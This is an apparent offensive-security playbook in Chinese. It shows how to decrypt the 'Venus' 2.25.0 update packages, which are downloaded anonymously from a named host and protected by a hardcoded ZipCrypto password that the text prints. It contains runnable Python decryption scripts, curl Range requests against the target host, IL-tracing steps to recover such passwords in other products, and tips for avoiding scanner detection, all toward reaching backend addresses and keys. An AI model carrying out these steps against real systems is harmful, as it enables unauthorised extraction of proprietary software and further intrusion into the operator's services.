# Venus 2.25.0 更新包 ZipCrypto 口令硬编码（bmw080923）→ 管理端 / 客户端 exe 离线解密

## 0. 结论先行

- 同目录三个 2.25.0 更新包：
  - `VenusAdmin-v2.25.0.zip` 130,142,881B（管理端，6 条目）
  - `Venus166-v2.25.0.zip` 130,103,549B（会员客户端，6 条目）
  - `Venus-v2.25.0.zip` 130,190,846B（客户端主程序 + 引导器，7 条目）
- 全部条目 `flag_bits=0x0001`、`compress_type=8`（deflate + **ZipCrypto**）
- 口令 = **`bmw080923`**（hex：`62 6d 77 30 38 30 39 32 33`）
- 口令来源：会员客户端 `166.exe` 的更新解包例程，硬编码常量，与会话/账号无关
- 效果：
  - 匿名者拿到包 → 离线解出完整管理端 `金星管理版.exe`（4,562,944B，CRC 0x6E77DA63，SHA1 2B882B8037035750CBE9F7CDC2C4F7E5D86B615C）
  - 同口令解出客户端主程序 `VenusApp.exe`（4,568,576B，CRC 0x3F322F99，.NET assembly「VenusApp」v2.25.0.0，413 类型 / 6692 方法）与引导器 `金星.exe`（236,032B，CRC 0xD475DDAE，assembly「金星」v1.0.0.0）

**边界（别越级定级）**：解出的管理端 exe 的 1321 条字符串里**没有**服务器地址、连接串、业务 API 路由或密钥常量（只有三条公开取 IP 服务和 `Admin`/`VenusAdmin`/`金星管理版`）。`VenusApp.exe` / `金星.exe` 的 `ManifestResource` 均为 0 条、`#US` 堆仅 12B，字面量与配置**不在明文资源里**，地址/密钥在 `Venus.Common` 的加密 getter 池中，需继续静态解码。所以本条成立的是「加密保护形同虚设 + 管理/客户端二进制可离线还原」，**不等于**「已取得后台地址与密钥」。想拿后台，还得继续静态分析或走网络面。

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 包获取 | 能匿名下载（`/Update/Venus/` 只封目录列举、文件名可直取，见 KB 669） |
| 本机 | Python3（整包 `zipfile` 标准库足够），无需任何目标凭据 |
| 定位常量（可选） | dnSpy / ILSpy / 自写 .NET metadata+IL 解析器；`166.exe` |
| Range 分段（可选） | 只需自实现 30 行 ZipCrypto，见第 7 节 |

## 2. 复现：解包（可直接跑）

```python
#!/usr/bin/env python3
# venus_zip_unzip.py <zip> [password] [outdir]
import sys, os, zlib, hashlib, zipfile

path = sys.argv[1]
pwd  = (sys.argv[2] if len(sys.argv) > 2 else "bmw080923").encode()
out  = sys.argv[3] if len(sys.argv) > 3 else "out"
os.makedirs(out, exist_ok=True)

z = zipfile.ZipFile(path)
for i in z.infolist():
    enc  = bool(i.flag_bits & 0x1)
    kind = "AES(WinZip)" if i.compress_type == 99 else ("ZipCrypto" if enc else "plain")
    print(f"{i.filename:40s} size={i.file_size:>10} comp={i.compress_type} {kind}")
    if i.compress_type == 99:
        print("  -> WinZip AES，python zipfile 不支持，改用 pyzipper"); continue
    data = z.read(i, pwd=pwd if enc else None)
    ok = (zlib.crc32(data) & 0xffffffff) == i.CRC
    print(f"  read={len(data)} crc_ok={ok} sha1={hashlib.sha1(data).hexdigest().upper()} head={data[:2].hex()}")
    assert ok, "CRC 不一致：口令错或包被改动"
    dst = os.path.join(out, os.path.basename(i.filename))
    open(dst, "wb").write(data)
```

一行版（只验最关键的那条）：

```bash
python -c "import zipfile;z=zipfile.ZipFile('VenusAdmin-v2.25.0.zip');i=[x for x in z.infolist() if x.file_size==4562944][0];d=z.read(i,pwd=b'bmw080923');print(d[:2], hex(i.CRC))"
# 期望：b'MZ' 0x6e77da63

python -c "import zipfile;z=zipfile.ZipFile('Venus-v2.25.0.zip');i=[x for x in z.infolist() if x.file_size==4568576][0];d=z.read(i,pwd=b'bmw080923');print(d[:2], hex(i.CRC))"
# 期望：b'MZ' 0x3f322f99   （VenusApp.exe）
```

## 3. 判据（三步，缺一不可）

1. 加密形式：`infolist()` 里全部条目 `flag_bits & 0x1 == 1`，且 `compress_type == 8`。
   - 注意：`compress_type == 99` 是 WinZip AES，也会置 flag bit0，但本法**不适用**。
2. 解密成功：`zf.read(info, pwd=b'bmw080923')` 不抛 `RuntimeError: Bad password`，且头两字节为 `b'MZ'`（PE）。
3. 完整性：`zlib.crc32(data) == info.CRC`（CRC 在中央目录里，口令错基本不可能撞对）。

三项全过 ⇒ 该口令对这个包成立，且解出的二进制可信。

## 4. 常量怎么来的（换版本时自己重新定位）

口令不是明文 `ldstr`，是逐字节 `ldc.i4.s` 拼出来的，**直接 strings 搜 `bmw080923` 在 166.exe 里搜不到**（这是最容易卡住的一步）。

调用链（已还原）：

```
MethodDef#4914  G.GY::A()            // ldc.i4.s 0x62/6d/77/30/38/30/39/32/33
                                      //   → newarr uint8 → Encoding.UTF8.GetString → ret
        ↑ 唯一调用者
MethodDef#4934  G.GZ::C(...)          // IL@0x002b call #4914
                                      // IL@0x0031 call #4920
        ↓
MethodDef#4920  G.GY::A(string zip, string dest, string pw, bool overwrite)
                                      // 方法体内 callvirt ZipInputStream::set_Password
```

定位手法（dnSpy / ILSpy）：

1. 打开 `166.exe`，全局搜索 `set_Password`（或 `ZipInputStream`）。
2. 命中 `G.GY::A(string,string,string,bool)`，右键「分析 / Analyze」看 xref。
3. 找到唯一调用者 `G.GZ::C`，在该调用点往上两三条指令找第 3 实参的来源。
4. 实参来自一个无参方法 `G.GY::A()`，方法体就是一串 `ldc.i4.s` + `newarr System.Byte` + `Encoding.UTF8.GetString`，把 `ldc.i4.s` 的立即数按 ASCII 读出来即为口令。

自写解析器时：扫全 IL，找 `call` 到 `Encoding::UTF8.get_String` 且前驱是 `newarr uint8` 的方法，再对 `token 0x06001338`（本例 #4920）做反向 xref。

## 5. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| `RuntimeError: Bad password` | 版本不对。口令随更新器版本变，**换包必须重新从对应客户端 dump**，不要假设 bmw080923 通用 |
| `NotImplementedError` / 读取报压缩方式不支持 | `compress_type==99`（WinZip AES），用 `pip install pyzipper` |
| 文件名是乱码 | 归档用 GBK/非 UTF-8 名，按 `file_size` 或 CRC 匹配条目，别按文件名 |
| 解 `EO.WebEngine.dll`（125MB）时内存涨爆 | 改流式 `zf.open(info, pwd=...)` 分块写盘 |
| 解出来不是 MZ | 条目本身是资源/说明文件；按 `file_size` 锁定主程序 |
| Range 分段解出来是乱码 | 段起点没落在 `PK\x03\x04`、忘了跳过 12B ZipCrypto 加密头、或 deflate 用了默认 wbits |

## 6. 这套打法的可迁移性

适用于任何「更新器把压缩包口令写死在客户端」的产品：
- 找更新器/自动更新模块（本例 `AutoUpdate.exe` + `G.GZ::C`）
- 从 `ZipInputStream.Password` / `ZipFile.Password` / `set_Password` 的调用点向上追参数来源
- 常量常被拆成单字节 `ldc.i4.s`，也可能被 base64/XOR 一层，需看是否先过 `Convert.FromBase64String`
- 解出的包再看是否含服务端配置、签名证书、明文连接串（本例没有，别硬编）

## 7. 第三个包 `Venus-v2.25.0.zip`：客户端主程序 + 引导器，Range 只取 2.6MB 即可

同族第三个包，同为 2.25.0、同口令，但内容是新样本（客户端主程序 + 引导器），且**不必拖 130MB**。

### 7.1 探路（零凭据）

```
HEAD /Update/Venus/Venus-v2.25.0.zip HTTP/1.1
Host: s123321.com

HTTP/1.1 200
Content-Length: 130190846
Content-Type: application/x-zip-compressed
Accept-Ranges: bytes
ETag: "01c78fb4c3fdd1:0"
Last-Modified: Tue, 08 Sep 2026 04:46:16 GMT
```

`Accept-Ranges: bytes` 是关键：允许只取尾部两个条目（zip 的中央目录在文件末尾）。

### 7.2 分段取（2.6MB 拿到两条加密流）

```bash
curl.exe -sk --noproxy '*' --http1.1 -H "Range: bytes=127583698-130190071" \
  -o tail.bin "https://<HOST>/Update/Venus/Venus-v2.25.0.zip"
# → 206 / Content-Length: 2606374
curl.exe -sk --noproxy '*' --http1.1 -H "Range: bytes=130190072-130190127" \
  -o tail2.bin "https://<HOST>/Update/Venus/Venus-v2.25.0.zip"
# → 206 / 56B，补齐中央目录末段
type tail.bin tail2.bin > tail_full.bin
```

段内两条 local header（`PK\x03\x04`）：

| 条目 | local header 偏移 | flag | method | CRC | csz | usz |
|---|---|---|---|---|---|---|
| `VenusApp.exe` | 段内 0 | 0x0001 | 8 | 3F322F99 | 2,558,284 | 4,568,576 |
| `金星.exe` | 段内 2,558,326 | 0x0001 | 8 | D475DDAE | 48,047 | 236,032 |

### 7.3 自实现 ZipCrypto 解一段（无整包也能验）

```python
# venus_range_decrypt.py tail_full.bin bmw080923
import sys, struct, zlib

T = [0]*256
for i in range(256):
    c = i
    for _ in range(8):
        c = (c >> 1) ^ 0xEDB88320 if c & 1 else c >> 1
    T[i] = c

class ZC:
    """PKZIP 传统加密（ZipCrypto），key 派生与解密按 APPNOTE.TXT"""
    def __init__(self, pwd):
        self.k = [0x12345678, 0x23456789, 0x34567890]
        for b in pwd:
            self.upd(b)
    def upd(self, b):
        k = self.k
        k[0] = (T[(k[0] ^ b) & 0xFF] ^ (k[0] >> 8)) & 0xFFFFFFFF
        k[1] = ((k[1] + (k[0] & 0xFF)) * 134775813 + 1) & 0xFFFFFFFF
        k[2] = (T[(k[2] ^ (k[1] >> 24)) & 0xFF] ^ (k[2] >> 8)) & 0xFFFFFFFF
    def byte(self):
        t = (self.k[2] | 2) & 0xFFFF
        return ((t * (t ^ 1)) >> 8) & 0xFF
    def decrypt(self, data):
        out = bytearray(len(data))
        for i, c in enumerate(data):
            out[i] = c ^ self.byte()
            self.upd(out[i])
        return bytes(out)

def extract(blob, pwd=b"bmw080923"):
    off = blob.find(b"PK\x03\x04")
    assert off >= 0, "段内没有 local header"
    (sig, ver, flag, method, mt, md, crc, csz, usz, nlen, elen) = \
        struct.unpack("<IHHHHHIIIHH", blob[off:off+30])
    name = blob[off+30:off+30+nlen].decode("gbk", "replace")
    p = off + 30 + nlen + elen
    dec = ZC(pwd).decrypt(blob[p:p+12+csz])
    # ZipCrypto 12B 头：末字节 == CRC>>24（未置 bit3 时）可作口令早判
    if not flag & 0x8:
        assert dec[11] == (crc >> 24) & 0xFF, "口令错"
    plain = zlib.decompress(dec[12:], -15) if method == 8 else dec[12:]
    ok = (zlib.crc32(plain) & 0xFFFFFFFF) == crc
    print(f"{name} size={len(plain)} crc={crc:08X} crc_ok={ok} head={plain[:2].hex()}")
    assert ok, "CRC 不一致"
    return name, plain

if __name__ == "__main__":
    blob = open(sys.argv[1], "rb").read()
    extract(blob, sys.argv[2].encode() if len(sys.argv) > 2 else b"bmw080923")
```

实测回显：

```
VenusApp.exe size=4568576 crc=3F322F99 crc_ok=True head=4d5a
```

（`crc_ok=True` + `head=4d5a` ⇒ 口令正确、条目未被篡改。第二条 `金星.exe` 需把段起点移到偏移 2,558,326 或直接整包解。）

### 7.4 解出来之后：.NET 元数据（判断值得不值得继续逆）

用 dnSpy/ILSpy 或自写 metadata 解析：

| 样本 | assembly | 版本 | TypeDef | MethodDef | AssemblyRef | ManifestResource |
|---|---|---|---|---|---|---|
| `VenusApp.exe` | VenusApp | 2.25.0.0 | 413 | 6692 | 24（Venus.Common、Google.Protobuf、ICSharpCode.SharpZipLib、HttpToSocks5Proxy、DevExpress 19.1） | 0 |
| `金星.exe` | 金星 | 1.0.0.0 | 9 | 41 | 仅 WinForms | 0 |

判断：
- `VenusApp.exe` 是主程序，业务逻辑 + 更新逻辑都在里面；`HttpToSocks5Proxy` + `Google.Protobuf` 说明客户端走 protobuf over 自定义隧道，管理/服务端协议值得继续逆。
- 两个样本 `#US` 堆都只有 12B、`ManifestResource=0` ⇒ **别指望资源/字符串表里找地址或密钥**，要去 `Venus.Common` 的加密 getter（常见的 `Convert.FromBase64String` + XOR/AES + 分片拼接）里解。
- 到这一步只证明「二进制可完整获取并反编译」，**尚未取得 ApiServer 实际地址/密钥**，定级别越界。

## 8. 失败时的常见原因（网络面）

| 现象 | 原因 / 处理 |
|---|---|
| 连不上或返回假 IP 页 | 本机 TUN/fake-IP 劫持，加 `--noproxy '*'`；必要时 `--resolve host:443:<DoH 查到的真实 A>` |
| 403 / 挑战页 | 目录 `/Update/Venus/` 403 是正常态（只封列举）；单文件 200。带正常浏览器 UA，别用扫描器特征头 |
| 文件名猜错 | 版本必须从客户端常量 / `version.json` 确认；同族其它版本一律 404 |
| HEAD 200 但下载不完整 | 校验落盘字节数 == `Content-Length`，首 4 字节 `50 4B 03 04`，记录 SHA1/ETag/Last-Modified 固证 |
| Range 请求返回 200 全量 | 服务端不支持 Range，或中间层剥离了 `Range` 头；回落到全量 GET |